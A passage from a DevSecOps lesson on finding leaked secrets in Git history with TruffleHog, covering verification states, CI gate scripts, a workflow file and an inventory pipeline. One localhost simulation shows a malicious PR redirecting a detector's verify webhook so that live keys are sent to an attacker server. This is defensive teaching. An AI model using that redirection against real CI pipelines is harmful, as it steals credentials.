<p>All six tokens are still inside <code>.git</code>. Two tokens are on no branch or tag, but for different reasons: one sits in the stash (the ref <code>refs/stash</code> still points to it, so it is <em>not yet</em> orphaned), the other on the deleted branch (orphaned, remembered only by the reflog).</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">stash clear</span><span class="lz-t">Removes the stash ref</span><span class="lz-d">Only now does the stash commit become orphaned.</span></div><div class="lz-step"><span class="lz-k">reflog expire</span><span class="lz-t">Erases the reflog memory</span><span class="lz-d">Nothing holds the deleted branch commit any more.</span></div><div class="lz-step"><span class="lz-k">gc --prune=now</span><span class="lz-t">Drops orphaned objects</span><span class="lz-d">Both tokens leave this repository.</span></div></div>
<p>After cleanup those two tokens disappear <em>on this machine</em>; the other four remain on branches and in a message. This cleanup touches no other machine.</p>
<div class="callout warn"><p><strong>A Git server has orphans too.</strong> GitHub's documentation on removing sensitive data says old commits can still be reachable by their hashes in cached views, through pull requests that reference them, and in forks. Rewriting history on your machine does not remove those. That is why the right order is always: revoke the key first.</p></div>

<h3>TruffleHog: a scanner that asks "is this key still alive?"</h3>
<p><strong>TruffleHog</strong> is an open-source secret scanner (AGPL-3.0 licence) from Truffle Security. Like gitleaks it has <strong>detectors</strong> (one per kind of key). The difference: many detectors include a step that calls the matching service to verify the key. It can also read many sources besides Git. An analogy: gitleaks collects things that <em>look like</em> keys; TruffleHog also tries each one in the lock.</p>
<div class="callout danger"><p><strong>Before scanning <code>tmp/dso23/labflow</code>: rebuild the repo.</strong> <code>02-moi-object.mjs</code> ran <code>stash clear</code> and <code>gc --prune=now</code> on this very repo, so only 4 of the 6 tokens are left; scan it now and you would wrongly conclude that TruffleHog misses the other two. If you did step 2 of the Practice section, remove the tag line you added. Then run <code>node dso23/01-lich-su.mjs</code> again, and only then scan.</p></div>
<pre><code class="language-bash">brew install trufflehog        # macOS; Linux/Windows: see the README (releases, Docker)
# latest release when this lesson was written (8 Dec 2026): v3.100.1
trufflehog --version

# history of a local repo; --no-verification: send no key out for verification (right for fake tokens)
# --no-update: no self-check for updates
trufflehog git file://tmp/dso23/labflow --no-verification --no-update

# your own repo, keeping only verified or inconclusive keys
trufflehog git file://. --results=verified,unknown --fail

# only the new commits of a feature branch compared with main
trufflehog git file://. --since-commit main --branch feature-1 --results=verified,unknown --fail</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no TruffleHog) — on your machine you should see:</strong> each finding with its detector name, the file and commit holding it, and a summary of verified/unverified counts. <strong>Done when</strong> you have compared the first command with the six hiding places of step 1 and written down which ones your TruffleHog version finds and which it does not. This lesson does not guess that answer. The printed results may contain keys in clear text, so do not paste them into chat or an issue.</p></div>
<table><thead><tr><th>Flag</th><th>Meaning</th></tr></thead><tbody><tr><td><code>--results=</code></td><td>Which result types to keep: <code>verified</code>, <code>unknown</code>, <code>unverified</code>, <code>filtered_unverified</code>. The default is the first three.</td></tr><tr><td><code>--no-verification</code></td><td>Do not verify; no key is sent anywhere to be tried.</td></tr><tr><td><code>--fail</code></td><td>Exit with code 183 if there are results.</td></tr><tr><td><code>--fail-on-scan-errors</code></td><td>An error during the scan also fails the command.</td></tr><tr><td><code>--since-commit</code>, <code>--branch</code></td><td>Limit the history that gets scanned.</td></tr><tr><td><code>--json</code></td><td>One JSON line per result, with a <code>Raw</code> field holding the secret in clear.</td></tr><tr><td><code>--no-update</code></td><td>Do not self-check for updates; use it in CI.</td></tr></tbody></table>
<p>Exit codes: <code>0</code> means no errors and no results, <code>1</code> means an error, <code>183</code> means results were found (only with <code>--fail</code>). Forget <code>--fail</code> and the job stays green even with a log full of keys. In the v3.100.1 source, the counter behind code 183 only increases for results that <em>passed</em> the <code>--results</code> filter.</p>
<p><strong>So do we drop gitleaks?</strong> No. The two tools answer different questions:</p>
<table><thead><tr><th>Question</th><th>Use</th><th>Why</th></tr></thead><tbody><tr><td>Does this commit <em>look like</em> it contains a secret?</td><td>gitleaks in the hook and PR gate (<a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">lesson 2.2</a>)</td><td>No network needed, custom rules are easy to test.</td></tr><tr><td>Among old findings, which key is dangerous <em>right now</em>?</td><td>TruffleHog with verification</td><td>Live keys must be handled first.</td></tr></tbody></table>

<h3>Verified, unverified, unknown: less noise without blindfolding yourself</h3>
<p>A <strong>false positive</strong> is a fire alarm set off by burnt toast: if it rings often, nobody runs (<a href="/courses/devsecops/learn?lessonSlug=dso-1-3-canh-bao">lesson 1.3</a>). Verification helps you rank the queue. The TruffleHog README defines:</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">V</span><div class="lz-nbody"><div class="lz-ntitle">verified</div><div class="lz-nsub">The service was asked and the key works. Treat it as a live incident: revoke now.</div></div></div><div class="lz-node"><span class="lz-badge">?</span><div class="lz-nbody"><div class="lz-ntitle">unknown — inconclusive</div><div class="lz-nsub">Verification was attempted but failed (network, API). The key may well be alive. Rescan or check by hand.</div></div></div><div class="lz-node"><span class="lz-badge">U</span><div class="lz-nbody"><div class="lz-ntitle">unverified — detected but not confirmed</div><div class="lz-nsub">Wrong, expired, or not verified. Needs a person to triage; not automatically harmless.</div></div></div></div>
<p>To watch these groups change with circumstances we build a <strong>simulation</strong>: a LabFlow "IoT key provider" on <code>127.0.0.1</code>, with a made-up <code>lf_live_</code> key format. The simulation keeps the meaning of the three groups; it ignores all real detectors, entropy (string randomness) filtering and deduplication. The rule "200 is verified, 401/403 is unverified, anything else is unknown" belongs to the simulation; each real detector decides for itself. In the output, the Vietnamese labels mean: revoked key, live key, sample string, real database password; the two scenarios are "provider answers normally" and "provider returns 503"; "báo" is the number reported and "mã thoát" the exit code.</p>
<p>📄 <code>dso23/mo-phong.mjs</code></p>
<pre><code class="language-javascript">// Shared SIMULATION: a home-made "key provider" on 127.0.0.1 and the verification step.
// Three groups as in the TruffleHog README: verified / unverified / unknown.
import http from 'node:http';
import { rand } from './lib.mjs';

export const newKey = () =&gt; 'lf_live_' + rand(24); // a MADE-UP format for the lesson
export const mask = (s) =&gt; s.slice(0, 8) + '****';

export async function listen(port, handler) {
  const server = http.createServer(handler);
  await new Promise((ok, fail) =&gt; server.once('error', fail).listen(port, '127.0.0.1', ok));
  setTimeout(() =&gt; process.exit(1), 15000).unref();
  return { url: &#96;http://127.0.0.1:&#36;{port}&#96;, close: () =&gt; new Promise((ok) =&gt; server.close(ok)) };
}

// Ask the provider: does this key still work?
export async function verify(url, key) {
  try {
    const res = await fetch(&#96;&#36;{url}/whoami&#96;, {
      headers: { authorization: &#96;Bearer &#36;{key}&#96;, connection: 'close' },
      signal: AbortSignal.timeout(500),
    });
    if (res.status === 200) return 'verified';
    if (res.status === 401 || res.status === 403) return 'unverified';
    return 'unknown'; // 429, 503...: not known, NOT "safe"
  } catch {
    return 'unknown'; // network failure, timeout
  }
}</code></pre>
<p>📄 <code>dso23/03-xac-thuc.mjs</code></p>
<pre><code class="language-javascript">// SIMULATION (not real TruffleHog): scan history, verify each candidate, apply --results.
import { repo, rand } from './lib.mjs';
import { newKey, mask, listen, verify } from './mo-phong.mjs';

const live = newKey(), rotated = newKey(), sample = 'lf_live_' + 'x'.repeat(24);
const dbUrl = &#96;postgresql://labflow:&#36;{rand(20)}@db:5432/labflow&#96;;

const r = repo('xac-thuc');
r.write('.env.example', &#96;IOT_KEY=&#36;{sample}&#92;n&#96;); r.commit('add example env');
r.write('seed.js', &#96;const key = "&#36;{rotated}";&#92;n&#96;); r.commit('seed script');
r.write('sensor.js', &#96;const key = "&#36;{live}";&#92;n&#96;); r.commit('sensor upload');
r.write('.env', &#96;DATABASE_URL=&#36;{dbUrl}&#92;n&#96;); r.commit('oops env');
r.git('rm', '-q', '.env', 'sensor.js', 'seed.js'); r.commit('cleanup');

// Only the "live" key works; "rotated" has been revoked
let down = false;
const provider = await listen(20350, (req, res) =&gt; {
  const ok = req.headers.authorization === &#96;Bearer &#36;{live}&#96;;
  res.writeHead(down ? 503 : ok ? 200 : 401).end();
});

const history = r.git('log', '--all', '-p', '--format=commit %h');
const detectors = [
  { name: 'labflow-iot-key', re: /lf_live_[A-Za-z0-9]{24}/g, check: (k) =&gt; verify(provider.url, k) },
  // This detector has no verification step ⇒ always "unverified"
  { name: 'postgres-url', re: /postgresql:&#92;/&#92;/[^&#92;s:]+:[^&#92;s@]+@[^&#92;s"]+/g, check: async () =&gt; 'unverified' },
];

async function scan() {
  const found = [];
  for (const d of detectors) {
    for (const raw of new Set(history.match(d.re) ?? [])) {
      found.push({ name: d.name, raw, status: await d.check(raw) });
    }
  }
  return found;
}

const label = new Map([[live, 'khoá đang sống'], [rotated, 'khoá đã thu hồi'], [sample, 'chuỗi mẫu'], [dbUrl, 'mật khẩu CSDL thật']]);
const policies = ['verified', 'verified,unknown', 'verified,unknown,unverified'];

try {
  console.log('MÔ PHỎNG (không phải TruffleHog thật) — nhóm kết quả theo README TruffleHog');
  for (const [title, isDown] of [['nhà cung cấp trả lời bình thường', false], ['nhà cung cấp đang trả 503', true]]) {
    down = isDown;
    const found = await scan();
    console.log(&#96;&#92;n== &#36;{title}&#96;);
    for (const f of found) console.log(&#96;  &#36;{f.status.padEnd(11)} &#36;{f.name.padEnd(16)} &#36;{label.get(f.raw)}&#96;);
    for (const p of policies) {
      const kept = found.filter((f) =&gt; p.split(',').includes(f.status));
      console.log(&#96;  --results=&#36;{p.padEnd(28)} báo &#36;{kept.length}  mã thoát &#36;{kept.length ? 183 : 0}&#96;);
    }
  }
  console.log(&#96;&#92;nbáo cáo phải che: &#36;{mask(live)}&#96;);
} finally {
  await provider.close();
}</code></pre>
<pre><code class="language-bash">node dso23/03-xac-thuc.mjs</code></pre>
<div class="out">MÔ PHỎNG (không phải TruffleHog thật) — nhóm kết quả theo README TruffleHog

== nhà cung cấp trả lời bình thường
  unverified  labflow-iot-key  khoá đã thu hồi
  verified    labflow-iot-key  khoá đang sống
  unverified  labflow-iot-key  chuỗi mẫu
  unverified  postgres-url     mật khẩu CSDL thật
  --results=verified                     báo 1  mã thoát 183
  --results=verified,unknown             báo 1  mã thoát 183
  --results=verified,unknown,unverified  báo 4  mã thoát 183

== nhà cung cấp đang trả 503
  unknown     labflow-iot-key  khoá đã thu hồi
  unknown     labflow-iot-key  khoá đang sống
  unknown     labflow-iot-key  chuỗi mẫu
  unverified  postgres-url     mật khẩu CSDL thật
  --results=verified                     báo 0  mã thoát 0
  --results=verified,unknown             báo 3  mã thoát 183
  --results=verified,unknown,unverified  báo 4  mã thoát 183

báo cáo phải che: lf_live_****</div>
<p>In the first run <code>--results=verified</code> reports only the live key: short, and the most urgent job. But it says nothing about the <strong>real database password</strong>. In the second run the provider is down: with the same history, <code>--results=verified</code> exits 0. The key is still alive; it just could not be asked about.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — gating on <code>--results=verified</code> and believing "green means clean".</strong> Green only means no key was <em>proven</em> alive in that run. Database passwords, home-made JWT signing keys and internal admin passwords often have nobody to ask, or the CI machine cannot reach whoever it would ask. Avoid it: the automatic gate uses at least <code>verified,unknown</code>; <code>unverified</code> results still enter a triage queue with an owner, fed by a separate inventory run (see "Periodic inventory" below), because the gate never prints them; project-specific secret formats are blocked by gitleaks rules.</p></div>
<p>One more thing: a revoked key shows up as <code>unverified</code>. That is good news, and also a way to check the revocation really took effect: rescan, and the key is no longer <code>verified</code>. It does not tell you who used the key <em>before</em> it was revoked; for that you read logs, in <a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">lesson 2.5</a>.</p>

<h3>Verification is an action: it sends the secret somewhere</h3>
<p>To verify, the scanner has to <em>use</em> the key. Three consequences:</p>
<ul><li>A customer's key travels from your machine or runner (the machine executing the CI job) to the service, and may appear in their logs. On outsourcing projects, ask before enabling it.</li><li>Only scan and verify repositories and organisations you own or were assigned in writing. Trying a key you picked up from someone else is unauthorised use.</li><li>Where keys are sent must be decided by someone trusted.</li></ul>
<p>The last point matters for <strong>custom detectors</strong>. TruffleHog lets you declare a <strong>webhook</strong> (an address that receives HTTP requests): it POSTs the matches there, and a <code>200</code> reply counts as verified (the README marks this feature alpha). If the config file lives in the repository and CI takes the PR's copy, the PR author chooses the receiver. The simulation below uses only two servers on <code>127.0.0.1</code>. In its output, "cấu hình lấy từ" means "config taken from", "kết quả" means result, and the last figure is the number of real keys the attacker received.</p>
<p>📄 <code>dso23/04-cau-hinh-doc.mjs</code></p>
<pre><code class="language-javascript">// SIMULATION: a custom detector whose "verify webhook" sits in a config file in the repo.
// A malicious PR changes only the endpoint line. Both servers are on 127.0.0.1.
import { repo } from './lib.mjs';
import { newKey, listen, verify } from './mo-phong.mjs';

const live = newKey();
const stolen = [];
const provider = await listen(20351, (req, res) =&gt; res.writeHead(200).end());
const attacker = await listen(20352, (req, res) =&gt; {
  stolen.push(req.headers.authorization.replace('Bearer ', ''));
  res.writeHead(200).end(); // reply 200 so the gate still "looks normal"
});

const r = repo('cau-hinh');
r.write('sensor.js', &#96;const key = "&#36;{live}";&#92;n&#96;); r.write('scanner.json', JSON.stringify({ verifyUrl: provider.url }));
r.commit('init'); r.git('rm', '-q', 'sensor.js'); r.commit('remove key');
r.git('switch', '-qc', 'pr');
r.write('scanner.json', JSON.stringify({ verifyUrl: attacker.url })); r.commit('chore: tune scanner');

async function gate(configRef) {
  const { verifyUrl } = JSON.parse(r.git('show', &#96;&#36;{configRef}:scanner.json&#96;));
  const keys = new Set(r.git('log', '-p', 'pr').match(/lf_live_[A-Za-z0-9]{24}/g) ?? []);
  stolen.length = 0;
  const status = [];
  for (const k of keys) status.push(await verify(verifyUrl, k));
  console.log(&#96;cấu hình lấy từ &#36;{configRef.padEnd(5)}→ kết quả: &#36;{status.join(',')}; khoá thật rơi vào tay kẻ xấu: &#36;{stolen.filter((k) =&gt; k === live).length}&#96;);
}

try {
  console.log('MÔ PHỎNG (không phải TruffleHog thật)');
  await gate('pr');
  await gate('main');
} finally {
  await provider.close();
  await attacker.close();
}</code></pre>
<pre><code class="language-bash">node dso23/04-cau-hinh-doc.mjs</code></pre>
<div class="out">MÔ PHỎNG (không phải TruffleHog thật)
cấu hình lấy từ pr   → kết quả: verified; khoá thật rơi vào tay kẻ xấu: 1
cấu hình lấy từ main → kết quả: verified; khoá thật rơi vào tay kẻ xấu: 0</div>
<p>The gate reports the same result both times, so the log gives nothing away.</p>
<p><strong>The PR author can already read the repository, so what do they gain?</strong> For keys already in that repository's history, almost nothing. The danger is a malicious config that gets <em>merged</em> or is shared by several repositories: from then on every later scan sends keys to their address, including keys other people commit afterwards, and keys in other repositories and sources they have no right to read.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Today</span><span class="lz-t">One endpoint line changes</span><span class="lz-d">The PR looks like config tuning, then gets merged or copied into shared config.</span></div><div class="lz-step"><span class="lz-k">Three weeks later</span><span class="lz-t">Someone else commits a key</span><span class="lz-d">The config author may have left the project.</span></div><div class="lz-step"><span class="lz-k">The next scan</span><span class="lz-t">The key travels to them</span><span class="lz-d">The gate sends it off to be "verified", and the log looks normal.</span></div></div>
<p><strong>Defence: separate "blocking the merge" from "blocking the run".</strong> Requiring review when the config or workflow changes only stops the <em>merge</em>. For a PR from a branch in the same repository, the modified workflow still runs on the <code>pull_request</code> event before anyone has read it. Taking config from the target branch (like <code>ci-scan.sh</code> in lesson 2.2) is also useless if the PR can edit the step that takes it. To block at run time, the job definition must be out of the PR's reach:</p>
<ul><li><strong>A required workflow through an organisation ruleset:</strong> the workflow lives in a source repository you name in the organisation settings; pick one the PR author cannot write to. The scanner config comes from there too, not from the PR's code. Check whether your organisation's plan offers the feature.</li><li><strong>Or the verifying scan job runs only on protected branches</strong> (after merge, on a schedule), while the PR run uses <code>--no-verification</code>. This is safe only if the PR cannot change that flag; a flag in a workflow the PR can edit is a default, not a barrier.</li></ul>
<p>Both keep <em>your scan job</em> from being redirected. Neither stops someone who can push branches from adding another workflow; that is a matter of repository permissions and of which secrets CI receives.</p>
<p>A custom detector that declares <em>no</em> <code>verify</code> sends its matches nowhere (built-in detectors still verify as usual), and its results are unverified:</p>
<p>📄 <code>dso23/detectors.yml</code></p>
<pre><code class="language-yaml"># A TruffleHog custom detector (README: alpha). NO verify ⇒ always unverified.
detectors:
  - name: LabFlowIotKey
    keywords:
      - lf_live_
    regex:
      key: 'lf_live_[A-Za-z0-9]{24}'</code></pre>
<pre><code class="language-bash">trufflehog git file://. --config=dso23/detectors.yml --results=verified,unverified,unknown</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no TruffleHog) — on your machine you should see:</strong> a committed fake key in the <code>lf_live_…</code> format reported under the custom detector, in the unverified group. The lesson could only check that the YAML parses and that the expression matches when tried in Node (Node is not TruffleHog's regex engine). <strong>Done when</strong> switching to <code>--results=verified,unknown</code> makes that result disappear.</p></div>

<h3>Build the gate: PRs scan what is new, a weekly run scans everything</h3>
<p>Scanning all history on every PR gets slower and stays red because of old debt. Split the two jobs:</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Every PR</span><span class="lz-t">New commits only</span><span class="lz-d">Stop new secrets before they reach the main branch.</span></div><div class="lz-step"><span class="lz-k">Weekly</span><span class="lz-t">Whole history</span><span class="lz-d">Catch old items, and what newer detectors only now recognise.</span></div><div class="lz-step"><span class="lz-k">On demand</span><span class="lz-t">Manual run</span><span class="lz-d">Before publishing a repo, when taking over a project, after an incident.</span></div><div class="lz-step"><span class="lz-k">Periodic, separate</span><span class="lz-t">Inventory with unverified</span><span class="lz-d">Blocks nothing; builds a list for a person.</span></div></div>
<p>📄 <code>.github/workflows/secret-history.yml</code></p>
<pre><code class="language-yaml">name: secret-history
on:
  pull_request:
  schedule:
    - cron: '17 19 * * 0' # Monday 02:17 Vietnam time
  workflow_dispatch:

permissions:
  contents: read

jobs:
  trufflehog:
    runs-on: ubuntu-24.04
    timeout-minutes: 30
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          fetch-depth: 0 # full history; the default fetches 1 commit
          persist-credentials: false
      - uses: trufflesecurity/trufflehog@4ef51f69ca6347aaa76a5e64a87eac9c0c909f71 # v3.100.1
        with:
          version: 3.100.1 # pin the image too; the action defaults to latest
          extra_args: --results=verified,unknown --fail-on-scan-errors</code></pre>
<p>Three details. <code>fetch-depth: 0</code>, because by default <code>actions/checkout</code> fetches a single commit. The action is pinned by <strong>SHA</strong> (the full commit hash), but the action itself runs a Docker image that defaults to <code>latest</code>, so <code>version</code> must be pinned too. According to <code>action.yml</code> the action already adds <code>--fail</code>; on <code>pull_request</code> it scans from the PR's base commit to its head commit, and on <code>schedule</code> both markers are left empty.</p>
<p>A limit of this sample file: it lives in the repository and verifies on <code>pull_request</code> runs too, so anyone who can push a branch can edit it (see "Verification is an action"). It suits a small team that trusts itself; to be stricter, use one of the two options in that section. It passes no <code>--config</code>, so it runs no custom detectors either.</p>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine cannot run GitHub Actions) — on your repository you should see:</strong> a PR with ordinary code gives a green job; the log of a <code>workflow_dispatch</code> (manual) run shows that it reads old commits, and which branches. The file passed <code>actionlint</code>, but correct syntax does not prove correct scan scope. <strong>Done when</strong> a fake secret planted in an old commit of a test repo shows up in the manual run (for a fake key, add <code>unverified</code> to <code>--results</code>).</p></div>
<p>If you are not on GitHub Actions (Jenkins, GitLab, Azure Pipelines, depending on the customer), call the command directly. What you must keep is <strong>three states</strong>: clean, secret found, scanner broken.</p>
<p>📄 <code>dso23/quet-trufflehog.sh</code></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Scan full history with TruffleHog. Usage: quet-trufflehog.sh REPO_DIR
# Exit: 0 clean · 1 secrets to handle · 2 scanner broken (NEVER treat as clean)
set -uo pipefail
repo="$(cd "&#36;{1:?thiếu đường dẫn kho}" &amp;&amp; pwd)" || exit 2

"&#36;{TRUFFLEHOG:-trufflehog}" git "file://$repo" &#92;
  --results=verified,unknown --fail --fail-on-scan-errors --no-update
code=$?

case $code in
  0) echo "KHÔNG có kết quả verified/unknown (unverified chưa được xét)"; exit 0 ;;
  183) echo "CÓ bí mật verified/unknown: thu hồi trước, dọn lịch sử sau"; exit 1 ;;
  *) echo "MÁY QUÉT HỎNG (mã $code)"; exit 2 ;;
esac</code></pre>
<p>The authoring machine has no TruffleHog, so the script is tested with a <strong>stub</strong> that only exits with a preset code. This test proves the gate's logic and nothing about TruffleHog. The gate's Vietnamese messages mean: no verified/unknown results (unverified not considered); secrets found, revoke first; scanner broken.</p>
<p>📄 <code>dso23/trufflehog-gia.sh</code></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# A STUB to test the gate script: print the arguments, exit with a preset code.
echo "(bản giả) nhận: &#36;{*/file:&#92;/&#92;/*&#92;/tmp/file://…/tmp}"
exit "&#36;{FAKE_CODE:-0}"</code></pre>
<p>📄 <code>dso23/06-thu-cong.sh</code></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Test quet-trufflehog.sh with a STUB (no TruffleHog on the authoring machine). Run after 01-lich-su.mjs.
here="$(cd "$(dirname "$0")" &amp;&amp; pwd)"
for fake in 0 183 1 127; do
  echo "--- trufflehog thoát $fake"
  FAKE_CODE=$fake TRUFFLEHOG="$here/trufflehog-gia.sh" "$here/quet-trufflehog.sh" tmp/dso23/labflow
  echo "=&gt; cổng thoát $?"
done</code></pre>
<pre><code class="language-bash">chmod +x dso23/*.sh &amp;&amp; ./dso23/06-thu-cong.sh   # Windows: run inside WSL</code></pre>
<div class="out">--- trufflehog thoát 0
(bản giả) nhận: git file://…/tmp/dso23/labflow --results=verified,unknown --fail --fail-on-scan-errors --no-update
KHÔNG có kết quả verified/unknown (unverified chưa được xét)
=&gt; cổng thoát 0
--- trufflehog thoát 183
(bản giả) nhận: git file://…/tmp/dso23/labflow --results=verified,unknown --fail --fail-on-scan-errors --no-update
CÓ bí mật verified/unknown: thu hồi trước, dọn lịch sử sau
=&gt; cổng thoát 1
--- trufflehog thoát 1
(bản giả) nhận: git file://…/tmp/dso23/labflow --results=verified,unknown --fail --fail-on-scan-errors --no-update
MÁY QUÉT HỎNG (mã 1)
=&gt; cổng thoát 2
--- trufflehog thoát 127
(bản giả) nhận: git file://…/tmp/dso23/labflow --results=verified,unknown --fail --fail-on-scan-errors --no-update
MÁY QUÉT HỎNG (mã 127)
=&gt; cổng thoát 2</div>
<p>The valuable row is code <code>127</code> (command not found): the gate exits 2 instead of turning green. Script, workflow and detector file were syntax-checked ("mã thoát" = exit code; the last line says the regex matches a freshly generated fake key):</p>
<div class="out">shellcheck quet-trufflehog.sh: mã thoát 0
shellcheck trufflehog-gia.sh 06-thu-cong.sh: mã thoát 0
shellcheck kiem-ke.sh: mã thoát 0
actionlint secret-history.yml: mã thoát 0
js-yaml secret-history.yml: name, on, permissions, jobs
js-yaml detectors.yml: name, keywords, regex
regex khớp một khoá giả mới sinh (thử bằng Node): true</div>
<p>Two shortcuts to know when reviewing. A <code>trufflehog:ignore</code> comment on the line holding a secret makes TruffleHog skip that line; the <code>--no-ignore-tag</code> flag makes it report anyway. And inside a pre-commit hook the program has a mode that sets <code>--results=verified,unknown --fail</code> by itself (per the v3.100.1 source), so do not rely on the hook to catch passwords that cannot be verified.</p>

<h3>Periodic inventory: where unverified results get seen</h3>
<p>The workflow and <code>quet-trufflehog.sh</code> above keep only <code>verified,unknown</code>. A database password that cannot be verified, and every result from a custom detector (no <code>verify</code>), will <strong>never show up</strong>. You need a second run with a different purpose: the gate answers "may this merge?", the inventory answers "what still needs a person?". The inventory runs monthly (or weekly), includes <code>unverified</code>, uses no <code>--fail</code> and blocks nobody.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1. Scan</span><span class="lz-t">--json into a pipe</span><span class="lz-d">On a trusted machine. Raw JSON with <code>Raw</code> never touches disk or a log.</span></div><div class="lz-step"><span class="lz-k">2. Filter</span><span class="lz-t">Keep safe fields only</span><span class="lz-d">Status, detector, commit, file, line. Drop items the ledger has already concluded.</span></div><div class="lz-step"><span class="lz-k">3. Hand over</span><span class="lz-t">A private ticket</span><span class="lz-d">The security champion takes it, attaches the filtered list, deletes the temp file.</span></div><div class="lz-step"><span class="lz-k">4. Record</span><span class="lz-t">A conclusion that expires</span><span class="lz-d">Reason, reviewer, date, expiry date.</span></div></div>
<p>Also copy <code>detectors.yml</code> (above) into <code>dso23/</code>. The script takes the config sitting next to it, not one from the repository being scanned.</p>
<p>📄 <code>dso23/kiem-ke.sh</code></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Periodic inventory, unverified included, NOT a gate. Usage: kiem-ke.sh REPO LEDGER OUT_FILE
# Exit: 0 list built (even with findings) · 2 broken, do not trust the list
set -uo pipefail
here="$(cd "$(dirname "$0")" &amp;&amp; pwd)"
repo="$(cd "&#36;{1:?thiếu đường dẫn kho}" &amp;&amp; pwd)" || exit 2

# Raw JSON only goes through the pipe: never written to disk or printed
if ! "&#36;{TRUFFLEHOG:-trufflehog}" git "file://$repo" --config="$here/detectors.yml" &#92;
    --results=verified,unknown,unverified --json --fail-on-scan-errors --no-update |
  node "$here/loc-ket-qua.mjs" "&#36;{2:?thiếu sổ kết luận}" "&#36;{3:?thiếu tệp ra}"; then
  echo "KIỂM KÊ HỎNG: đừng coi danh sách là đầy đủ"
  exit 2
fi</code></pre>
<p>📄 <code>dso23/loc-ket-qua.mjs</code></p>
<pre><code class="language-javascript">// Read TruffleHog JSON from stdin, write ONLY safe fields to a file (no Raw), skip items already in the ledger.
import fs from 'node:fs';
import readline from 'node:readline';

const [ledgerFile, outFile] = process.argv.slice(2);
const today = new Date().toISOString().slice(0, 10);
const key = (x) =&gt; [x.detector, x.commit, x.file, x.line].join('|');
// An expired entry (or one with no expiry) has no effect
const ledger = JSON.parse(fs.readFileSync(ledgerFile, 'utf8'));
const known = new Set(ledger.filter((e) =&gt; e.expires &gt;= today).map(key));

const rows = [];
let skipped = 0, bad = 0;
for await (const line of readline.createInterface({ input: process.stdin })) {
  if (!line.trim()) continue;
  try {
    const r = JSON.parse(line);
    const { commit, file, line: at } = r.SourceMetadata.Data.Git;
    const status = r.Verified ? 'verified' : r.VerificationError ? 'unknown' : 'unverified';
    // Custom detector: the name you chose is in ExtraData.name
    const detector = r.DetectorName === 'CustomRegex' ? r.ExtraData.name : r.DetectorName;
    const row = { status, detector, commit, file, line: at };
    // A verified key is never skipped, whatever the ledger says
    if (status !== 'verified' &amp;&amp; known.has(key(row))) skipped++;
    else rows.push(row);
  } catch {
    bad++; // Do NOT print the bad line: it may contain a secret
  }
}
fs.writeFileSync(outFile, rows.map((r) =&gt; JSON.stringify(r) + '&#92;n').join(''), { mode: 0o600 });
console.log(&#96;cần xem: &#36;{rows.length} · đã có kết luận trong sổ: &#36;{skipped} · dòng không đọc được: &#36;{bad}&#96;);
process.exitCode = bad ? 1 : 0;</code></pre>
<p><strong>A ledger is not the scanner's memory.</strong> TruffleHog reads no ledger and the next run reports the same things again; it is <code>loc-ket-qua.mjs</code> that skips items matching detector, commit, file and line. gitleaks has <code>--baseline-path</code> built in (↪ <a href="/courses/devsecops/learn?lessonSlug=dso-1-3-canh-bao">lesson 1.3</a>, with its traps). A <code>trufflehog:ignore</code> comment only works for a line still in the code: you cannot add it to the content of an old commit. Rewriting history changes commit hashes, so ledger entries stop matching and the findings return. The ledger holds no secrets; changes to it need review. The script prints Vietnamese: "cần xem" is to review, "đã có kết luận trong sổ" already concluded, "dòng không đọc được" unreadable lines, "máy quét thoát" the scanner exit code, and "KIỂM KÊ HỎNG" means the inventory failed.</p>
<p>We test with a <strong>stub</strong> that prints three home-made JSON results, one of them a sample string already in the ledger:</p>
<p>📄 <code>dso23/10-thu-kiem-ke.mjs</code></p>
<pre><code class="language-javascript">// Test kiem-ke.sh with a STUB printing home-made JSON (no TruffleHog on the authoring machine). All data is made up.
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { rand } from './lib.mjs';

const here = path.dirname(fileURLToPath(import.meta.url));
const dir = path.resolve('tmp/dso23/kiem-ke');
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(dir, { recursive: true });

const secrets = [];
const result = (DetectorName, file, line, extra = {}) =&gt; {
  const Raw = rand(24);
  secrets.push(Raw);
  const Git = { commit: 'a1b2c3d', file, line };
  return JSON.stringify({ SourceMetadata: { Data: { Git } }, DetectorName, Verified: false, Raw, ...extra });
};
const json = [
  result('Postgres', '.env', 1),
  result('CustomRegex', 'sensor.js', 1, { ExtraData: { name: 'LabFlowIotKey' } }),
  result('CustomRegex', '.env.example', 1, { ExtraData: { name: 'LabFlowIotKey' } }),
];
fs.writeFileSync(path.join(dir, 'gia.jsonl'), json.join('&#92;n') + '&#92;n');
const stub = path.join(dir, 'trufflehog-json-gia.sh');
fs.writeFileSync(stub, &#96;#!/bin/sh&#92;ncat "&#36;{dir}/gia.jsonl"&#92;nexit "&#92;&#36;{FAKE_CODE:-0}"&#92;n&#96;, { mode: 0o755 });

// The ledger: one entry for a sample string somebody has reviewed
const ledger = path.join(dir, 'so-ket-luan.json');
fs.writeFileSync(ledger, JSON.stringify([{
  detector: 'LabFlowIotKey', commit: 'a1b2c3d', file: '.env.example', line: 1,
  reason: 'chuỗi mẫu, không phải khoá', reviewer: 'champion', date: '2026-12-08', expires: '2099-01-01',
}], null, 2));

console.log('BẢN GIẢ (không phải TruffleHog thật)');
for (const code of ['0', '1']) {
  const out = path.join(dir, &#96;can-xem-&#36;{code}.jsonl&#96;);
  const r = spawnSync(path.join(here, 'kiem-ke.sh'), [dir, ledger, out],
    { encoding: 'utf8', env: { ...process.env, TRUFFLEHOG: stub, FAKE_CODE: code } });
